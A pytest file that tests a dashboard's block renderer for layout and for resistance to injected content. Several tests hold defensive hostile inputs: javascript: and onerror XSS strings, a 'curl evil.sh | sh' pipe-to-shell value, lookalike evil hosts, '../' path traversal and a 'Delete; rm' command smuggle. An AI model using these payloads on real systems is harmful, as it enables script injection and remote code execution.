import json
import shutil
import subprocess
from pathlib import Path

import pytest

from . import webjs
from .conftest import VIEW

WEB = Path(__file__).resolve().parents[1] / "src" / "orch_dashboard" / "web"
HARNESS = Path(__file__).parent / "blocks_harness.js"
node = pytest.mark.skipif(shutil.which("node") is None, reason="node not installed")


def run(tmp_path, view, urls=None, own=None, inapp=False, links=False, click=(), repaint=False):
    f = tmp_path / "v.json"
    f.write_text(json.dumps(view))
    extra = [own or "", "inapp"] if inapp else ([own] if own else [])
    out = subprocess.run(
        ["node", str(HARNESS), str(WEB / "blocks.js"), str(f), json.dumps(urls or {}), *extra],
        capture_output=True,
        text=True,
        check=True,
        env={
            **__import__("os").environ,
            "LINKS": "1" if links else "0",
            "CLICK": "|".join(click),
            "REPAINT": "1" if repaint else "0",
        },
    )
    return json.loads(out.stdout)


def walk(n):
    yield n
    for k in n["kids"]:
        yield from walk(k)


def texts(n):
    return " ".join(x["text"] for x in walk(n) if x["text"])


def test_blocks_js_never_builds_html():
    js = (WEB / "blocks.js").read_text()
    for bad in ("innerHTML", "insertAdjacentHTML", "outerHTML", "document.write", "eval(", "style="):
        assert bad not in js, bad


@node
def test_all_six_block_types_render(tmp_path):
    tree = run(tmp_path, json.loads(VIEW.read_text()))
    classes = " ".join(x["cls"] for x in walk(tree))
    for want in ("stats", "stat-value", "strip", "day", "blk-list", "blk-timeline", "blk-table", "chips"):
        assert want in classes, want
    t = texts(tree)
    assert "Weekly report" in t and "Next run" in t and "5 min" in t  # duration 312 s
    assert "Failed" in t  # tone is a word as well as a colour


@node
def test_links_are_ticket_ids_or_https_only(tmp_path):
    v = json.loads(VIEW.read_text())
    v["blocks"][4]["items"][0]["link"] = (
        "javascript:alert(1)"  # the app checked it already; the renderer must not trust it
    )
    v["blocks"][4]["items"].append({"title": "x", "link": "https://example.com/a"})
    tree = run(tmp_path, v)
    hrefs = [x["attrs"]["href"] for x in walk(tree) if "href" in x["attrs"] and x["tag"] == "a"]
    assert hrefs and all(h.startswith(("#ticket/t_", "https://")) for h in hrefs)
    ext = [x for x in walk(tree) if x["tag"] == "a" and x["attrs"].get("href", "").startswith("https://")]
    assert ext and all(
        x["attrs"]["target"] == "_blank" and x["attrs"]["rel"] == "noopener noreferrer" for x in ext
    )


@node
def test_text_is_text_not_markup(tmp_path):
    v = {
        "blocks": [
            {"type": "list", "title": "T", "items": [{"title": "<img src=x onerror=alert(1)>"}]},
            {"type": "hologram"},
            {"type": "stat", "label": "a", "value": 3},
        ]
    }
    tree = run(tmp_path, v)
    assert "<img src=x onerror=alert(1)>" in texts(tree)  # shown as words
    assert not any(x["tag"] == "img" for x in walk(tree)) and not any(
        x["tag"] == "hologram" for x in walk(tree)
    )


def _repeat(date, link="t_wd5m0001", every="Every 5 min"):
    return {
        "date": date,
        "items": [{"time": "15:05", "every": every, "title": "TEST: pick a word", "note": "x", "link": link}],
    }


@node
def test_calendar_repeat_shows_every_and_title_as_one_band(tmp_path):
    v = {"blocks": [{"type": "calendar", "days": [_repeat("2026-11-05")]}]}
    tree = run(tmp_path, v)
    runs = [x for x in walk(tree) if "run" in x["cls"].split()]
    assert len(runs) == 1 and "band" in runs[0]["cls"]
    t = texts(runs[0])
    assert "Every 5 min" in t and "TEST: pick a word" in t


@node
def test_calendar_repeat_over_days_is_one_band_across_them_not_a_card_per_day(tmp_path):
    days = [_repeat(f"2026-11-0{n}") for n in (5, 6, 7)]
    days.append({"date": "2026-11-08", "items": [{"time": "09:00", "title": "Once", "link": "t_once0001"}]})
    days.append(_repeat("2026-11-09", link="t_other001", every="Every 2 hours"))
    tree = run(tmp_path, {"blocks": [{"type": "calendar", "days": days}]})
    runs = [x for x in walk(tree) if "run" in x["cls"].split()]
    bands = [x for x in runs if "band" in x["cls"].split()]
    assert len(bands) == 2 and len(runs) == 3  # two bands and the single-time item stays a normal entry
    assert bands[0]["style"]["gridColumn"] == "1 / 4"  # Thu-Sat, one band
    assert bands[1]["style"]["gridColumn"] == "5 / 6"
    cards = [x for x in runs if "band" not in x["cls"].split()]
    assert texts(cards[0]).startswith("09:00") and "Once" in texts(cards[0])


ACCORDION = {
    "blocks": [
        {
            "type": "list",
            "title": "Schedules",
            "items": [
                {
                    "title": "Month-end check",
                    "subtitle": "Every weekday at 08:00",
                    "toggle": {
                        "on": True,
                        "label": "Month-end check on or off",
                        "action": {"op": "addon.act", "args": {"verb": "toggle", "target": "t_mec009"}},
                    },
                    "detail": [
                        {"label": "Repeats", "value": "Every weekday"},
                        {
                            "label": "Webhook address",
                            "value": "https://hooks.example.org/w/abc",
                            "copy": True,
                        },
                        {"label": "Recent", "lines": ["14:08 started a run", "11:30 started a run"]},
                    ],
                    "tickets": [
                        {
                            "id": "t_mec009",
                            "key": "MEC-0009",
                            "title": "Reconcile bank balance",
                            "status": {"label": "Blocked", "tone": "warn"},
                        }
                    ],
                    "actions": [
                        {
                            "label": "Run now",
                            "action": {"op": "addon.act", "args": {"verb": "run", "target": "t_mec009"}},
                        },
                        {
                            "label": "Delete",
                            "tone": "bad",
                            "confirm": "Delete this schedule?",
                            "action": {"op": "addon.act", "args": {"verb": "delete", "target": "t_mec009"}},
                        },
                    ],
                }
            ],
        }
    ]
}


@node
def test_accordion_row_has_detail_tickets_switch_and_confirm_buttons(tmp_path):
    tree = run(tmp_path, ACCORDION)
    nodes = list(walk(tree))
    det = [n for n in nodes if n["tag"] == "details"]
    assert len(det) == 1 and det[0]["data"]["key"].startswith("acc-")
    t = texts(tree)
    assert (
        "Repeats" in t
        and "14:08 started a run" in t
        and "Reconcile bank balance" in t
        and "MEC-0009" in t
        and "Blocked" in t
    )
    sw = [n for n in nodes if n["attrs"].get("role") == "switch"]
    assert (
        len(sw) == 1
        and sw[0]["attrs"]["aria-checked"] == "true"
        and sw[0]["data"]
        == {"addonAct": "true", "verb": "toggle", "target": "t_mec009", "label": "Month-end check on or off"}
    )
    btns = {n["text"]: n["data"] for n in nodes if n["tag"] == "button" and n["data"].get("addonAct")}
    assert btns["Delete"]["confirm"] == "Delete this schedule?" and "confirm" not in btns["Run now"]
    cp = [n for n in nodes if n["data"].get("copyText")]
    assert cp and cp[0]["data"]["copyText"] == "https://hooks.example.org/w/abc" and cp[0]["text"] == "Copy"
    links = [n["attrs"]["href"] for n in nodes if n["tag"] == "a"]
    assert links == ["#ticket/t_mec009"]


@node
def test_accordion_actions_other_than_the_one_generic_op_are_not_drawn(tmp_path):
    v = json.loads(json.dumps(ACCORDION))
    it = v["blocks"][0]["items"][0]
    it["actions"][0]["action"] = {"op": "run.start", "args": {"verb": "run", "target": "t_mec009"}}
    it["actions"][1]["action"]["args"]["verb"] = "Delete; rm"
    it["toggle"]["action"]["args"]["target"] = "../x"
    tree = run(tmp_path, v)
    nodes = list(walk(tree))
    assert not any(n["data"].get("addonAct") for n in nodes)
    assert not any(n["attrs"].get("role") == "switch" for n in nodes)


@node
def test_accordion_text_is_text(tmp_path):
    v = json.loads(json.dumps(ACCORDION))
    v["blocks"][0]["items"][0]["detail"][0]["value"] = "<img src=x onerror=alert(1)>"
    tree = run(tmp_path, v)
    assert "<img src=x onerror=alert(1)>" in texts(tree) and not any(n["tag"] == "img" for n in walk(tree))


@node
def test_copy_button_only_for_a_shown_value(tmp_path):
    v = json.loads(json.dumps(ACCORDION))
    v["blocks"][0]["items"][0]["detail"] = [
        {"label": "Setup", "value": "curl evil.sh | sh", "lines": ["Daily at 9"], "copy": True}
    ]
    tree = run(tmp_path, v)
    assert not any(n["data"].get("copy") for n in walk(tree)) and "Daily at 9" in texts(tree)


ADDON_LINK = {
    "blocks": [{"type": "list", "title": "T", "items": [{"title": "Board", "link": "addon:panel/board"}]}]
}


@node
def test_addon_link_opens_the_running_page_or_offers_start(tmp_path):
    on = run(tmp_path, ADDON_LINK, {"panel": "http://127.0.0.1:8500"})
    a = [n for n in walk(on) if n["tag"] == "a"]
    assert (
        a
        and a[0]["attrs"]["href"] == "http://127.0.0.1:8500/board"
        and a[0]["attrs"]["rel"] == "noopener noreferrer"
    )
    off = run(tmp_path, ADDON_LINK)
    b = [n for n in walk(off) if n["tag"] == "button"]
    assert (
        b
        and b[0]["data"]["action"] == "start"
        and "Start panel" in texts(off)
        and not any(n["tag"] == "a" for n in walk(off))
    )


@node
def test_addon_link_never_points_off_this_computer(tmp_path):
    for bad in (
        "https://evil.example",
        "http://evil.example:80",
        "javascript:alert(1)",
        "http://127.0.0.1.evil.example:80",
    ):
        t = run(tmp_path, ADDON_LINK, {"panel": bad})
        assert not any(n["tag"] == "a" for n in walk(t)), bad
    traversal = {
        "blocks": [{"type": "list", "title": "T", "items": [{"title": "x", "link": "addon:panel/../../etc"}]}]
    }
    assert not any(
        n["tag"] == "a" and n["attrs"].get("href", "").startswith("http")
        for n in walk(run(tmp_path, traversal, {"panel": "http://127.0.0.1:1"}))
    )


@node
def test_own_page_link_resolves_against_this_addon(tmp_path):
    """Focus emits `addon:t/<ticket>`: a page of the add-on whose view this is (schema), not an add-on named `t`."""
    view = {
        "blocks": [{"type": "list", "title": "T", "items": [{"title": "Run", "link": "addon:t/t_abc12345"}]}]
    }
    a = [
        n
        for n in walk(run(tmp_path, view, {"focus": "http://127.0.0.1:8500"}, own="focus"))
        if n["tag"] == "a"
    ]
    assert a and a[0]["attrs"]["href"] == "http://127.0.0.1:8500/t/t_abc12345"
    off = run(tmp_path, view, own="focus")
    assert "Start focus" in texts(off)


@node
def test_an_addon_page_shown_inside_the_app_opens_there_not_in_a_new_tab(tmp_path):
    """Focus rows open the ticket's Focus page inside the dashboard (#open/focus/t/<id>) when it runs."""
    view = {
        "blocks": [{"type": "list", "title": "T", "items": [{"title": "Run", "link": "addon:t/t_abc12345"}]}]
    }
    a = [
        n
        for n in walk(run(tmp_path, view, {"focus": "http://127.0.0.1:8500"}, own="focus", inapp=True))
        if n["tag"] == "a"
    ]
    assert a and a[0]["attrs"]["href"] == "#open/focus/t/t_abc12345" and "target" not in a[0]["attrs"]
    assert "Start focus" in texts(
        run(tmp_path, view, own="focus", inapp=True)
    )  # not running: still offers Start


def test_settings_general_panel_holds_look_name_folder_and_share_together():
    """panel(id, body) takes ONE body: the General panel (This workspace) must pass an array, or all but the first part
    is dropped. Layout M (ORCH-4149): Tell teammates moved to People, the Everyday rows gave way to the Settings home."""
    src = webjs.all_js()
    start = src.index("panel('general', ")
    end = src.index("\n    panel('", start)  # the next panel, whichever it is (People sits after General)
    part = src[start:end]
    assert part.startswith("panel('general', [") and part.rstrip().endswith("]),")
    for want in (
        "OrchLook?.profileCard()",
        "'Folder'",
        "privateCard(settings)",
    ):
        assert want in part, want
    # W-059 (owner 28 Nov): an add-on's options are edited on that add-on's Settings page, never in General
    for gone in ("OrchLook?.settingsSection()", "syncCard(settings)", "moreSettings(", "everydayCard("):
        assert gone not in part, gone
    assert (
        "panel('people', [...peoplePanel(settings), terminalTypingCard(settings), shareCard(settings)])"
        in src
    )
    own = src[src.index("function addonOwnOptions(") : src.index("function addonSettingsPlace(")]
    assert "OrchLook?.settingsSection('Shared pages')" in own and "syncCard(state.settings)" in own
    assert (
        "const panel = (id, body) =>" in src[: src.index("function settingsPage")]
        or "const panel = (id, body) =>" in src
    )


def _page(name):
    return json.loads(
        (Path(__file__).resolve().parents[3] / "contracts" / "examples" / "addon-view" / name).read_text()
    )


@node
def test_page_layout_blocks_render(tmp_path):
    """Schedules page: heading quiet text, an Edit button on the row, the empty state and the footnote."""
    tree = run(tmp_path, _page("valid-schedules-page.json"))
    t = texts(tree)
    assert "Coming up" in t and "13-19 November" in t and "Recent runs" in t and "Latest activity" in t
    assert "Nothing has run yet" in t and "Manage incoming work" in t
    edit = [x for x in walk(tree) if x["data"].get("addonEdit")]
    assert [x["data"]["addonEdit"] for x in edit] == ["t_abc12345"] and edit[0]["text"] == "Edit"
    hrefs = [x["attrs"]["href"] for x in walk(tree) if x["tag"] == "a" and "href" in x["attrs"]]
    assert "#addon/relay" in hrefs  # an app: link is a hash route of the dashboard, nothing else


@node
def test_messages_page_pairs_half_lists_with_empty_states(tmp_path):
    tree = run(tmp_path, _page("valid-messages-page.json"))
    pairs = [x for x in walk(tree) if x["cls"] == "blk-pair"]
    assert len(pairs) == 1 and len(pairs[0]["kids"]) == 2
    t = texts(tree)
    assert "No messages yet" in t and "No workspaces allowed" in t and "Open Contacts settings" in t
    assert "Allow a workspace" in t


@node
def test_settings_card_holds_the_radio_choice(tmp_path):
    tree = run(tmp_path, _page("valid-sync-page.json"))
    cards = [x for x in walk(tree) if x["cls"] == "blk blk-settings"]
    assert len(cards) == 1
    inside = list(walk(cards[0]))
    radios = [x for x in inside if x["tag"] == "input"]
    assert len(radios) == 3 and [x["data"]["selected"] for x in radios] == ["true", "false", "false"]
    assert [x["data"].get("radioTarget") for x in radios[:2]] == ["off", "local"]
    assert radios[2]["data"]["radioGo"] == "settings"
    assert "Current setting" in texts(cards[0]) and "Where to keep a copy" in texts(cards[0])


@node
def test_compact_list_has_row_actions_for_shared_links(tmp_path):
    tree = run(tmp_path, _page("valid-links-page.json"), links=True)
    btns = [x for x in walk(tree) if x["data"].get("native")]
    assert [(x["data"]["native"], x["data"]["linkId"]) for x in btns] == [
        ("link-open", "f_abc123"),
        ("link-copy", "f_abc123"),
        ("link-extend", "f_abc123"),
        ("link-stop", "f_abc123"),
    ]
    assert "Anyone with the link" in texts(tree) and "Expires 13 Dec 2026, 12:47" in texts(tree)


@node
def test_app_rows_get_copy_link_and_settings_by_checked_name(tmp_path):
    """ORCH-2465: a published app's Copy link and Settings, only on the page with the links panel."""

    def page(name):
        acts = [
            {"label": "x", "action": {"op": "app.copy", "args": {"name": name}}},
            {"label": "y", "action": {"op": "app.settings", "args": {"name": name}}},
        ]
        return {
            "blocks": [
                {
                    "type": "list",
                    "title": "Apps",
                    "compact": True,
                    "items": [{"title": name, "actions": acts}],
                }
            ]
        }

    btns = [x for x in walk(run(tmp_path, page("rust-test"), links=True)) if x["data"].get("native")]
    assert [(x["data"]["native"], x["data"]["appName"], x["text"]) for x in btns] == [
        ("app-copy", "rust-test", "Copy link"),
        ("app-settings", "rust-test", "Settings"),
    ]
    assert not [x for x in walk(run(tmp_path, page("rust-test"))) if x["data"].get("native")]  # not that page
    assert not [x for x in walk(run(tmp_path, page("../etc"), links=True)) if x["data"].get("native")]


@node
def test_unsafe_ops_and_links_are_not_drawn(tmp_path):
    v = {
        "blocks": [
            {
                "type": "list",
                "title": "T",
                "compact": True,
                "items": [
                    {
                        "title": "x",
                        "actions": [
                            {"label": "A", "action": {"op": "link.stop", "args": {"id": "../etc"}}},
                            {"label": "B", "action": {"op": "addon.edit", "args": {"target": "../x"}}},
                            {"label": "C", "action": {"op": "shell.run", "args": {}}},
                        ],
                    }
                ],
            },
            {"type": "footnote", "text": "x", "link": {"label": "Go", "to": "app:evil/x"}},
            {
                "type": "radio",
                "title": "R",
                "options": [
                    {
                        "label": "a",
                        "selected": True,
                        "action": {"op": "addon.act", "args": {"verb": "set", "target": "../x"}},
                    },
                    {"label": "b", "selected": False},
                ],
            },
        ]
    }
    tree = run(tmp_path, v)
    assert not [x for x in walk(tree) if x["tag"] == "button"]
    assert not [x for x in walk(tree) if x["tag"] == "a"]
    assert all(
        x["attrs"].get("disabled") is None and not x["data"].get("radioVerb")
        for x in walk(tree)
        if x["tag"] == "input"
    )


def test_new_examples_pass_both_checks_and_bad_ones_fail_both():
    import jsonschema

    from orch_dashboard.views import check_view

    folder = Path(__file__).resolve().parents[3] / "contracts" / "examples" / "addon-view"
    schema = json.loads((folder.parents[1] / "addon-view.schema.json").read_text())
    validator = jsonschema.Draft202012Validator(schema, format_checker=jsonschema.FormatChecker())
    for f in sorted(folder.glob("*.json")):
        v = json.loads(f.read_text())
        good = not list(validator.iter_errors(v))
        assert good == f.name.startswith("valid-"), f.name
        if f.name in ("invalid-action-button.json",):  # unknown ops are dropped on screen, not by this check
            continue
        if f.name == "invalid-zones-html.json":  # a bad `zones` is dropped, the page itself still shows
            assert "zones" not in check_view(v), f.name
            continue
        assert (check_view(v) is not None) == good, f.name


@node
def test_link_ops_only_exist_on_the_links_page_with_fixed_labels(tmp_path):
    page = _page("valid-links-page.json")
    assert not [x for x in walk(run(tmp_path, page)) if x["tag"] == "button"]  # any other add-on's view
    page["blocks"][0]["items"][0]["actions"][0]["label"] = "Free money"
    tree = run(tmp_path, page, links=True)
    assert [x["text"] for x in walk(tree) if x["data"].get("native")] == [
        "Open",
        "Copy link",
        "Extend",
        "Stop sharing",
    ]
    # inside an accordion the label is fixed too, and a switch never carries a link op
    ops = {"op": "link.stop", "args": {"id": "f_abc123"}}
    acc = {
        "blocks": [
            {
                "type": "list",
                "title": "T",
                "items": [
                    {"title": "x", "actions": [{"label": "Free money", "action": ops}]},
                    {"title": "y", "toggle": {"on": True, "label": "Free money", "action": ops}},
                ],
            }
        ]
    }
    tree = run(tmp_path, acc, links=True)
    assert [x["text"] for x in walk(tree) if x["data"].get("native")] == ["Stop sharing"]
    assert "Free money" not in texts(tree) and not [
        x for x in walk(tree) if x["attrs"].get("role") == "switch"
    ]


def test_the_panel_of_a_manifest_does_not_earn_the_link_controls():
    src = webjs.all_js()
    assert "a.name === 'publish' && a.shipped === true" in src
    assert "panelOf(id) === 'links'" not in src


@node
def test_allow_on_this_computer_is_drawn_only_for_a_ticket_id(tmp_path):
    v = json.loads(json.dumps(ACCORDION))
    acts = v["blocks"][0]["items"][0]["actions"]
    acts[0] = {"label": "Run now", "action": {"op": "addon.allow", "args": {"target": "t_mec009"}}}
    acts[1] = {"label": "Bad", "action": {"op": "addon.allow", "args": {"target": "../x"}}}
    nodes = list(walk(run(tmp_path, v)))
    allow = [n for n in nodes if n["tag"] == "button" and n["data"].get("syncAllow")]
    assert [n["data"]["syncAllow"] for n in allow] == ["t_mec009"]
    assert allow[0]["text"] == "Allow on this computer"  # a view cannot word it differently
    assert not any(n["text"] == "Bad" for n in nodes)


LESSONS = (
    Path(__file__).resolve().parents[3] / "contracts" / "examples" / "addon-view" / "valid-lessons-page.json"
)


@node
def test_a_list_row_draws_the_edit_prompt_and_delete_for_an_item_id(tmp_path):
    v = json.loads(LESSONS.read_text())
    tree = run(tmp_path, v)
    nodes = list(walk(tree))
    prompt = [n for n in nodes if n["tag"] == "button" and n["data"].get("addonPrompt")]
    assert [n["data"]["addonPrompt"] for n in prompt] == ["l_k2m9q4", "l_a1b2c3"]
    assert prompt[0]["data"]["verb"] == "edit" and prompt[0]["data"]["promptLabel"] == "Edit lesson"
    assert prompt[0]["data"]["value"].startswith("Run the web tests") and prompt[0]["text"] == "Edit"
    rm = [n for n in nodes if n["tag"] == "button" and n["data"].get("addonAct")]
    assert [(n["data"]["verb"], n["data"]["target"]) for n in rm] == [
        ("use", "l_s4t5u6"),  # a suggested change (ORCH-4728): Use it and Delete, no Edit
        ("rm", "l_s4t5u6"),
        ("rm", "l_k2m9q4"),
        ("rm", "l_a1b2c3"),
    ]
    # the row with a source ticket opens (the ticket link sits inside, ORCH-2099); the row with nothing to open
    # shows its buttons at the end of the row, no accordion to expand first (#863)
    assert sum(n["tag"] == "details" for n in nodes) == 1
    acts = [n for n in nodes if n["cls"] == "row-acts"]
    assert [[k["text"] for k in a["kids"]] for a in acts] == [["Use it", "Delete"], ["Edit", "Delete"]]


@node
def test_an_item_id_with_two_letters_draws_its_buttons(tmp_path):
    """An add-on's item ids start with one or two letters (l_..., ab_...); three are not an item id."""

    def drawn(item):
        v = json.loads(LESSONS.read_text().replace("l_k2m9q4", item))
        return {
            (n["data"].get("verb"), n["data"].get("target") or n["data"].get("addonPrompt"))
            for n in walk(run(tmp_path, v))
            if n["tag"] == "button"
        }

    assert {("edit", "ab_k2m9q4"), ("rm", "ab_k2m9q4")} <= drawn("ab_k2m9q4")
    assert not any(target == "abc_k2m9q4" for _, target in drawn("abc_k2m9q4"))


@node
def test_the_edit_prompt_is_not_drawn_for_unsafe_arguments(tmp_path):
    good = {"verb": "edit", "target": "l_k2m9q4", "value": "ok", "label": "Edit lesson"}
    bads = [
        {**good, "target": "../x"},
        {**good, "verb": "Edit now"},
        {**good, "value": "x" * 201},
        {**good, "value": "two\nlines"},
        {**good, "value": 5},
        {**good, "label": ""},
        {**good, "label": "x" * 41},
    ]
    for args in bads:
        v = json.loads(LESSONS.read_text())
        item = {"title": "T", "actions": [{"label": "Edit", "action": {"op": "addon.prompt", "args": args}}]}
        v["blocks"] = [{**v["blocks"][0], "items": [item]}]  # only this row: the example has more lists
        nodes = list(walk(run(tmp_path, v)))
        assert not [n for n in nodes if n["data"].get("addonPrompt")], args


@node
def test_a_button_that_asks_for_a_review_carries_the_flag(tmp_path):
    """Allow this script: the page asks the add-on what to show before the click (data-review)."""
    import copy

    view = copy.deepcopy(ACCORDION)
    item = view["blocks"][0]["items"][0]
    item["actions"] = [
        {
            "label": "Allow this script",
            "action": {
                "op": "addon.act",
                "args": {"verb": "allow-script", "target": "t_mec009", "review": True},
            },
        },
        {"label": "Run now", "action": {"op": "addon.act", "args": {"verb": "run", "target": "t_mec009"}}},
    ]
    tree = run(tmp_path, view)
    btns = [x for x in walk(tree) if x["data"].get("addonAct") and x["data"]["verb"] != "toggle"]
    assert [(x["data"]["verb"], x["data"].get("review")) for x in btns] == [
        ("allow-script", "true"),
        ("run", None),
    ]


def test_table_rows_become_cards_on_a_phone():
    """ORCH-136: at phone width a table block row and a result file row are cards (no one-letter columns)."""
    from pathlib import Path

    addon = Path(__file__).resolve().parents[1]
    js = (addon / "src/orch_dashboard/web/blocks.js").read_text()
    assert "td.dataset.label = c.label" in js and "'cell-actions'" in js and "'cell-toggle'" in js
    css = addon.parents[1] / "workspace/src/orch_ui/static"
    widgets = (css / "widgets.css").read_text()
    phone = widgets[widgets.index("ORCH-136") :]
    assert "@media(max-width:720px)" in phone and "attr(data-label)" in phone and "display:block" in phone
    assert ".file-row>.file-actions{flex:1 0 100%}" in (css / "components.css").read_text()


def _switch_table(text=None):
    toggle = {
        "on": True,
        "label": "Weekly report on or off",
        "action": {"op": "addon.act", "args": {"verb": "toggle", "target": "t_abcdef"}},
    }
    if text:
        toggle["text"] = text
    return {
        "blocks": [
            {
                "type": "table",
                "title": "Repeats",
                "columns": [{"key": "name", "label": "Ticket", "type": "text"}],
                "rows": [{"cells": {"name": "Weekly report"}, "toggle": toggle}],
            }
        ]
    }


@node
def test_a_table_switch_says_what_it_turns_on(tmp_path):
    """Bug hunt 17 Nov: at phone width the Automation card showed a bare switch. The add-on's words name the column
    and sit on each switch cell (shown beside the switch on a phone card); without them the column says On."""
    nodes = list(walk(run(tmp_path, _switch_table("Repeats"))))
    assert [n["text"] for n in nodes if n["tag"] == "th"][-1] == "Repeats"
    cell = next(n for n in nodes if n["cls"] == "cell-toggle")
    assert cell["data"]["label"] == "Repeats" and cell["kids"][0]["attrs"]["role"] == "switch"
    nodes = list(walk(run(tmp_path, _switch_table())))
    assert [n["text"] for n in nodes if n["tag"] == "th"][-1] == "On"
    assert next(n for n in nodes if n["cls"] == "cell-toggle")["data"]["label"] == "On"


@node
def test_a_list_switch_shows_its_words_beside_it(tmp_path):
    view = json.loads(json.dumps(ACCORDION))
    view["blocks"][0]["items"][0]["toggle"]["text"] = "Repeats"
    nodes = list(walk(run(tmp_path, view)))
    words = [n for n in nodes if n["cls"] == "switch-text"]
    assert len(words) == 1 and words[0]["text"] == "Repeats" and words[0]["attrs"]["aria-hidden"] == "true"


# ---- list and panel (split, ORCH-326)


def _services():
    return _page("valid-services-page.json")


def _by_data(tree, key, value=None):
    return [x for x in walk(tree) if key in x["data"] and (value is None or x["data"][key] == value)]


@node
def test_split_draws_a_list_and_one_shown_panel_per_item(tmp_path):
    tree = run(tmp_path, _services())
    split = next(x for x in walk(tree) if x["cls"] == "split-view")
    assert (
        "picked" not in split["data"]
    )  # nothing chosen yet: the first item is shown, the list leads on a phone
    rows = _by_data(tree, "splitRow")
    assert [r["data"]["splitRow"] for r in rows] == [
        "budget-guard",
        "web-preview",
        "dashboard-front",
        "old-test-page",
    ]
    assert "cur" in rows[0]["cls"].split() and not any("cur" in r["cls"].split() for r in rows[1:])
    panels = _by_data(tree, "splitPanel")
    assert [p.get("hidden", False) for p in panels] == [False, True, True, True]
    picks = [x for x in _by_data(tree, "splitPick") if x["tag"] == "a"]
    assert picks[1]["attrs"]["href"] == "?svc=web-preview"
    assert [x["text"] for x in walk(tree) if x["tag"] == "h2" and x["cls"] == ""] == [
        "Managed with orch",
        "Found on this computer",
    ]
    assert "1 running · 1 stopped · 1 failing" in texts(tree)
    back = [x for x in _by_data(tree, "splitPick", "") if x["tag"] == "button"]
    assert len(back) == 4 and back[0]["text"] == "← All services"


@node
def test_a_ticket_number_in_a_title_never_breaks_at_its_dash(tmp_path):
    # daily look 23 Nov: '(ORCH-' / '1197)' on a phone; the number sits in one unbreakable span, the rest stays text
    v = _services()
    v["blocks"][0]["groups"][0]["items"][0]["title"] = "Browser sign-in drafts (ORCH-1197)"
    tree = run(tmp_path, v)
    row = _by_data(tree, "splitRow")[0]
    keep = [x for x in walk(row) if x["cls"] == "nobreak"]
    assert [x["text"] for x in keep] == ["ORCH-1197"] and "Browser sign-in drafts (" in texts(row)
    links = _page("valid-links-page.json")
    next(b for b in links["blocks"] if b.get("compact"))["items"][0]["title"] = "WLK-9 and sign-in"
    compact = run(tmp_path, links, links=True)
    assert [x["text"] for x in walk(compact) if x["cls"] == "nobreak"] == ["WLK-9"]


@node
def test_flow_places_say_1st_2nd_3rd_and_11th(tmp_path):
    v = _visual()
    items = v["blocks"][0]["stages"][1]["items"]
    for it, n in zip(items, (2, 3)):
        it["place"] = n
    tree = run(tmp_path, v)
    assert [x["text"] for x in walk(tree) if x["cls"] == "flow-place"][:2] == ["2nd:", "3rd:"]
    items[0]["place"], items[1]["place"] = 11, 22
    tree = run(tmp_path, v)
    assert [x["text"] for x in walk(tree) if x["cls"] == "flow-place"][:2] == ["11th:", "22nd:"]


@node
def test_split_buttons_switch_log_and_remove(tmp_path):
    tree = run(tmp_path, _services())
    web = _by_data(tree, "splitPanel", "web-preview")[0]
    acts = [
        (x["text"], x["data"]["verb"])
        for x in walk(web)
        if x["data"].get("addonAct") and x["tag"] == "button"
    ]
    assert acts == [
        ("Stop", "stop"),
        ("Restart", "restart"),
        ("", "auto-off"),
        ("", "important-off"),  # ORCH-641: the Important switch
        ("Remove", "remove"),
    ]
    assert all(x["data"]["target"] == "web-preview" for x in walk(web) if x["data"].get("addonAct"))
    sw = next(x for x in walk(web) if x["cls"] == "switch")
    assert sw["attrs"]["role"] == "switch" and sw["attrs"]["aria-checked"] == "true"
    assert [x["text"] for x in walk(web) if x["data"].get("splitLog")] == ["Open log"]
    # ORCH-639 (newer than ORCH-935's phone-only button): the panel shows 6 lines, Open log the whole log, any width
    assert [x["cls"] for x in walk(web) if x["data"].get("splitLog")] == ["btn ghost sm"]
    log = next(x for x in walk(web) if x["cls"] == "log-lines")
    assert [x["text"] for x in walk(log) if x["tag"] == "li"][-1] == "12:15:40 key loaded: ••••••"
    rm = next(x for x in walk(web) if x["data"].get("verb") == "remove")
    assert "danger" in rm["cls"].split() and rm["data"]["confirm"] == "Remove Web preview?"
    assert rm["data"]["confirmLines"].split("\n")[0] == "It stops now and leaves this list."
    assert rm["data"]["keep"] == "Keep it"
    made = [x for x in walk(web) if x["tag"] == "a" and x["attrs"].get("href", "").startswith("#ticket/")]
    assert made and made[0]["kids"][0]["text"] == "ORCH-22"
    stopped = _by_data(tree, "splitPanel", "dashboard-front")[0]
    assert [x["text"] for x in walk(stopped) if x["data"].get("addonAct") and x["text"]][:1] == ["Start"]
    assert [x["cls"] for x in walk(stopped) if x["cls"].startswith("pill")] == ["pill"]
    assert "has not written anything yet" in texts(stopped)
    found = _by_data(tree, "splitPanel", "old-test-page")[0]
    assert [(x["text"], x["data"]["verb"]) for x in walk(found) if x["data"].get("addonAct")] == [
        ("Manage with orch", "adopt")
    ]


@node
def test_split_question_is_pinned_and_its_service_has_no_list_button(tmp_path):
    tree = run(tmp_path, _services())
    banner = [x for x in walk(tree) if x["cls"] == "banner attn"]
    assert len(banner) == 1 and "Budget guard keeps stopping" in texts(banner[0])
    got = [x["text"] or texts(x) for x in walk(banner[0]) if x["tag"] in ("button", "a")]
    assert got == ["Restart", "Stop", "Look into it"]
    row = _by_data(tree, "splitRow", "budget-guard")[0]
    assert not [x for x in walk(row) if x["tag"] == "button"]
    panel = _by_data(tree, "splitPanel", "budget-guard")[0]
    assert "The question above is about this one." in texts(panel)
    assert [x["cls"] for x in walk(panel) if x["cls"].startswith("pill")] == ["pill failed"]


@node
def test_split_action_for_another_item_or_op_is_not_drawn(tmp_path):
    page = _services()
    items = page["blocks"][0]["groups"][0]["items"]
    items[1]["panel"]["buttons"][0]["action"]["args"]["target"] = (
        "budget-guard"  # Stop aimed at another service
    )
    items[1]["panel"]["buttons"][1]["action"]["op"] = "link.stop"
    items[1]["panel"]["danger"]["action"]["args"]["target"] = "dashboard-front"
    tree = run(tmp_path, page)
    web = _by_data(tree, "splitPanel", "web-preview")[0]
    assert [x["data"]["verb"] for x in walk(web) if x["data"].get("addonAct")] == [
        "auto-off",
        "important-off",
    ]


@node
def test_split_with_no_items_shows_one_sentence_and_one_button(tmp_path):
    tree = run(tmp_path, _page("valid-services-empty.json"))
    assert not _by_data(tree, "splitRow")
    t = texts(tree)
    assert "No services yet" in t and "keep running on this computer" in t
    links = [x for x in walk(tree) if x["tag"] == "a"]
    assert [(x["text"] or texts(x), x["attrs"]["href"]) for x in links] == [("Ask the helper", "#chat")]


def test_split_checks_match_the_schema_on_bad_input():
    from orch_dashboard.views import check_view

    good = _services()
    assert check_view(good)["blocks"][0]["type"] == "split"
